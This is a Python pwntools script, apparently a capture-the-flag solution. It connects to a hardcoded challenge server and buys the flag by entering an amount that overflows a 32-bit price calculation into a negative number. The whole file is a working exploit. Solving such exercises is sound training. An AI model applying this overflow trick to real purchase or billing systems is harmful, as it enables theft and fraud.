#!/usr/bin/env python3
import sys
from pwn import *

# 關閉詳細日誌，確保乾淨輸出 Flag 到標準輸出
context.log_level = 'error'


ip = "140.113.207.245"
port = "30173"

try:
    # 2. 建立遠端連線
    conn = remote(ip, port)

    # 3. 進入選單：選 1 購買 Flag
    conn.recvuntil(b"Input your choice:")
    conn.sendline(b"1")

    # 4. 輸入數量：輸入一個會導致 999999 * amount 溢位成負數的大整數
    conn.recvuntil(b"Input the amount:")
    # 2147485 * 999999 會在 32-bit int 發生溢位變成負數
    conn.sendline(b"2147485")

    # 5. 接收所有回傳訊息
    res = conn.recvall(timeout=3).decode("utf-8", errors='ignore')

    # 6. 尋找 Flag 並精準輸出到 stdout
    found_flag = False
    for line in res.split('\n'):
        if "FLAG{" in line:
            print(line.strip())
            found_flag = True
            break
            
    if not found_flag:
        print("[-] Failed to catch the flag. Check the overflow value.", file=sys.stderr)

except Exception as e:
    print(f"[-] Connection error: {e}", file=sys.stderr)
    sys.exit(1)